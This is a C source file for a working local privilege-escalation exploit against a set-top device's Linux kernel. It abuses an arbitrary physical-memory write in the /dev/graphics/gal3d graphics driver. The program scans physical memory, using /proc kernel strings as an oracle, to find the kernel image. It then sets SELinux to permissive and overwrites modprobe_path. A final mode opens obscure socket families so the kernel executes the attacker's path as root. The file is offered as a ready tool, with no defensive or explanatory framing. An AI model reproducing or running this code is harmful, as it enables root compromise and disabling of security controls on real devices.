/* ghn3 — TIM Box kernel .data locator + write primitive.
 *
 * WRITE_DATA via /dev/graphics/gal3d = confirmed CPU-phys u32 write (cmd 18).
 * Kernel image is in low-mem [0,0x04800000): phys = _text_phys + (VA - _text).
 *   _text VA = 0xffffff8008080000, core offsets (robust, both builds agree):
 *     init_uts_ns      = _text + 0xcf79b8   (name struct, oracle = proc files)
 *     modprobe_path    = _text + 0xd02d20   (char[256] "/sbin/modprobe")
 *     selinux_enforcing= _text + 0xe36a24   (int, oracle = getenforce)
 *   _text_phys ~ 0x1826000 +- 0x200000 (unresolved; find via uts scan).
 *
 * init_uts_ns.name is char[390] @ +0x00..+0x189: every write lands on
 * string buffers -> SAFE oracle (no pointers). user_ns* @ +0x190 -> OFF LIMITS.
 *
 * Field offsets inside init_uts_ns -> proc file oracle:
 *   +0x04 ostype  +0x45 hostname  +0x86 osrelease  +0xc7 version  +0x149 domainname
 * version string is longest -> best coverage.
 *
 *   ./ghn3 w <phys> <val>          single u32 write
 *   ./ghn3 probe <uts_phys>        dense probe at ONE uts candidate (safe window)
 *   ./ghn3 scan <lo> <hi>          resumable linear scan, oracle proc files
 *   ./ghn3 selinux <_text_phys>    write 0 -> getenforce check
 *   ./ghn3 modprobe <_text_phys> <pathstr>  write path -> trigger module
 *   ./ghn3 selftest                confirm WRITE_DATA on own buffer via pagemap
 */
#include <stdio.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#define I_GCHAL 0x7530
typedef struct { uint64_t in,in_sz,out,out_sz; } DR;
typedef struct {
    uint32_t command,hw,core,status; uint64_t handle;
    uint32_t pid,engine,ignore,pad;
    union { struct { uint64_t queue; } Event; uint8_t raw[0x150]; } u;
} IF;
typedef struct { uint64_t next; uint8_t iface[0x190]; } QUEUE;
static int fd; static QUEUE*q;
static const char*STATE="/data/local/tmp/uts_scan.state";

static int wdat(unsigned phys,unsigned val){
    memset(q,0,sizeof*q);
    IF*e=(IF*)q->iface; e->command=18;
    *(uint32_t*)(e->u.raw+0)=phys; *(uint32_t*)(e->u.raw+4)=val;
    IF t; memset(&t,0,sizeof t); t.command=15; t.u.Event.queue=(uint64_t)(uintptr_t)q;
    DR a={(uint64_t)(uintptr_t)&t,0x190,(uint64_t)(uintptr_t)&t,0x190};
    int r=ioctl(fd,I_GCHAL,&a);
    return r<0?-1:(int)t.status;
}
static void rd(const char*f,char*b){int d=open(f,0);if(d<0){b[0]=0;return;}int n=read(d,b,255);b[n>0?n-1:0]=0;close(d);}
static const struct { unsigned off; const char*file; } F[]={
    {0x04,"/proc/sys/kernel/ostype"},
    {0x45,"/proc/sys/kernel/hostname"},
    {0x86,"/proc/sys/kernel/osrelease"},
    {0xc7,"/proc/sys/kernel/version"},
    {0x149,"/proc/sys/kernel/domainname"},
};
#define NF 5
static char en[32];
static void enf(){int d=open("/sys/fs/selinux/enforce",0);en[0]='?';en[1]=0;
    if(d>=0){int n=read(d,en,30);en[n>0?n-1:0]=0;close(d);}}

/* corrected offsets from _text */
#define OFF_UTS     0xcf79b8
#define OFF_MODP    0xd02d20
#define OFF_SELINUX 0xe36a24
#define XPWN 0x4e575058

int main(int c,char**v){setbuf(stdout,0);
    fd=open("/dev/graphics/gal3d",O_RDWR); if(fd<0)fd=open("/dev/gal3d",O_RDWR);
    if(fd<0){perror("gal3d");return 1;}
    q=mmap(0,0x1000,3,0x22,-1,0);
    if(q==MAP_FAILED){perror("mmap");return 1;}

    if(c>3&&v[1][0]=='w'){
        unsigned p=0,x=0; sscanf(v[2],"%x",&p); sscanf(v[3],"%x",&x);
        int st=wdat(p,x); printf("WRITE_DATA %08x <- %08x st=%d\n",p,x,st); return 0;
    }
    if(c>2&&!strcmp(v[1],"selinux")){
        unsigned P=0; sscanf(v[2],"%x",&P);
        unsigned p=P+OFF_SELINUX; enf();
        printf("enforce(before)=%s selinux_phys=%08x\n",en,p);
        int st=wdat(p,0); enf();
        printf("WRITE st=%d enforce(after)=%s\n",st,en);
        printf(en[0]=='0'?"*** PERMISSIVE -> SELinux off\n":"still %s\n",en);
        return 0;
    }
    if(c>3&&!strcmp(v[1],"modprobe")){
        unsigned P=0; sscanf(v[2],"%x",&P);
        const char*s=v[3]; unsigned p=P+OFF_MODP;
        printf("modprobe_phys=%08x path='%s'\n",p,s);
        /* write path string as u32s incl trailing NUL */
        char buf[256]; memset(buf,0,sizeof buf);
        strncpy(buf,s,255);
        unsigned n=(strlen(s)+4)/4*4;   /* bytes covering string+NUL */
        for(unsigned i=0;i<n;i+=4){
            unsigned w; memcpy(&w,buf+i,4);
            int st=wdat(p+i,w); printf("  +%x <- %08x st=%d\n",i,w,st);
        }
        printf("done. trigger request_module now.\n");
        return 0;
    }
    if(c>2&&!strcmp(v[1],"probe")){
        unsigned uts=0; sscanf(v[2],"%x",&uts);
        char base[NF][256],cur[256];
        for(int i=0;i<NF;i++){rd(F[i].file,base[i]);printf("%-36s %s\n",F[i].file,base[i]);}
        /* dense: XPWN every 4 over safe string window [+0x04..+0x188] */
        for(unsigned s=0x04;s<=0x188;s+=4) wdat(uts+s,XPWN);
        for(int i=0;i<NF;i++){rd(F[i].file,cur);
            if(strcmp(cur,base[i])){
                printf("*** HIT %s now='%s'\n",F[i].file,cur);
                printf("    init_uts=%08x _text_phys=%08x selinux=%08x modprobe=%08x\n",
                       uts,uts-OFF_UTS,uts-OFF_UTS+OFF_SELINUX,uts-OFF_UTS+OFF_MODP);
                return 0;
            }}
        printf("DONE no hit\n");return 0;
    }
    if(c>3&&!strcmp(v[1],"oscan")){
        /* linear ORACLE scan: write XPWN at each phys step=4, check proc
           oracle after EACH write. When phys lands inside a uts string
           (nodename/version/release/machine/domainname) oracle fires.
           Single write per step -> stops on first string hit, tolerates
           int/padding writes. resume via state file. */
        unsigned lo=0,hi=0; sscanf(v[2],"%x",&lo); sscanf(v[3],"%x",&hi);
        char base[NF][256],cur[256];
        for(int i=0;i<NF;i++){rd(F[i].file,base[i]);}
        unsigned start=lo; int sf=open(STATE,O_RDONLY);
        if(sf>=0){char b[32];int n=read(sf,b,31);b[n>0?n:0]=0;close(sf);
            unsigned r=0;sscanf(b,"%x",&r);if(r>lo&&r<hi)start=r;printf("resume @%08x\n",start);}
        for(unsigned p=start;p<hi;p+=4){
            wdat(p,XPWN);
            for(int i=0;i<NF;i++){rd(F[i].file,cur);
                if(strcmp(cur,base[i])){
                    printf("\n*** HIT %s @phys=%08x now='%s'\n",F[i].file,p,cur);
                    unsigned uts=(p>=F[i].off)?p-F[i].off:p;
                    printf("    init_uts~%08x _text_phys~%08x\n",uts,uts-OFF_UTS);
                    return 0;
                }}
            if(((p-lo)&0xFFF)==0){printf("..%08x\r",p);
                int d=open(STATE,O_WRONLY|O_CREAT|O_TRUNC,0666);
                if(d>=0){char b[32];int n=snprintf(b,32,"%08x",p);write(d,b,n);close(d);}}
        }
        printf("\nDONE no hit\n");return 0;
    }
    if(c>3&&!strcmp(v[1],"scan")){
        /* iterate ALIGNED _text_phys candidates in [lo,hi), sparse-probe
           uts_phys=P+0xcf79b8 at nodename+version slots. Aligned grid:
           _text_phys ≡ 0x80000 or 0 mod 0x200000. Few candidates, few writes
           -> minimal crash exposure per candidate. */
        unsigned lo=0,hi=0; sscanf(v[2],"%x",&lo); sscanf(v[3],"%x",&hi);
        char base[NF][256],cur[256];
        for(int i=0;i<NF;i++){rd(F[i].file,base[i]);printf("%-36s %s\n",F[i].file,base[i]);}
        unsigned start=lo; int sf=open(STATE,O_RDONLY);
        if(sf>=0){char b[32];int n=read(sf,b,31);b[n>0?n:0]=0;close(sf);
            unsigned r=0;sscanf(b,"%x",&r);if(r>lo&&r<hi)start=r;printf("resume @%08x\n",start);}
        unsigned S[]={0x45,0x49,0x4d,0xc7,0xcb,0xcf,0xd3}; /* nodename+version */
        for(unsigned P=(start&~0x1fffff);P<hi;P+=0x80000){
            unsigned uts=P+OFF_UTS;
            printf("== _text=%08x uts=%08x\n",P,uts);
            for(int s=0;s<7;s++){
                wdat(uts+S[s],XPWN);
                for(int i=0;i<NF;i++){rd(F[i].file,cur);
                    if(strcmp(cur,base[i])){
                        printf("*** HIT %s @phys=%08x now='%s'\n",F[i].file,uts+S[s],cur);
                        printf("    _text_phys=%08x selinux=%08x modprobe=%08x\n",
                               P,P+OFF_SELINUX,P+OFF_MODP);
                        return 0;
                    }}}
            int d=open(STATE,O_WRONLY|O_CREAT|O_TRUNC,0666);
            if(d>=0){char b[32];int n=snprintf(b,32,"%08x",P+0x80000);write(d,b,n);close(d);}
        }
        printf("DONE no hit\n");return 0;
    }
    if(c>1&&!strcmp(v[1],"selftest")){
        volatile unsigned*b=mmap(0,0x1000,3,0x22,-1,0);
        if(b==MAP_FAILED){perror("mmap");return 1;}
        b[0]=0xAAAA0001; mlock((void*)b,0x1000);
        unsigned long va=(unsigned long)(uintptr_t)b,ent=0;
        int pf=open("/proc/self/pagemap",0);
        if(pf>=0){lseek(pf,va/4096*8,0);read(pf,&ent,8);close(pf);}
        unsigned pfn=(unsigned)(ent&((1ULL<<55)-1));
        unsigned long phys=(unsigned long)pfn*4096+(va&0xfff);
        printf("va=%lx ent=%016llx phys=%lx marker=%08x\n",va,ent,phys,b[0]);
        int st=wdat((unsigned)phys,0x51AB1E00);
        printf("wdat st=%d marker=%08x\n",st,b[0]);
        printf(b[0]==0x51AB1E00?"*** WRITE_DATA CONFIRMED\n":"no change\n");
        return 0;
    }
    if(c>1&&!strcmp(v[1],"trig")){
        /* trigger request_module -> kernel execs modprobe_path.
           socket() on unregistered families/protocols -> net-pf-N request. */
        int t;
        /* unregistered/obscure address families */
        for(int f=30;f<=45;f++){ t=socket(f,2,0); if(t>=0){printf("af%d opened\n",f);close(t);}
                                 t=socket(f,3,0); if(t>=0)close(t); }
        /* AF_INET raw protocols that may need a module */
        for(int p=100;p<256;p++){ t=socket(2,3,p); if(t>=0)close(t); }
        /* AF_ALG crypto module request */
        struct { uint16_t fam; uint8_t type[14]; uint8_t feat; char name[64]; } a;
        memset(&a,0,sizeof a); a.fam=38; a.type[0]=2; memcpy(a.name,"pcbc(aes)",9);
        t=socket(38,2,0); if(t>=0){bind(t,(void*)&a,sizeof a);close(t);}
        printf("trig done\n");return 0;
    }
    printf("ghn3: w|probe|scan|selinux|modprobe|trig|selftest\n");
    return 0;
}
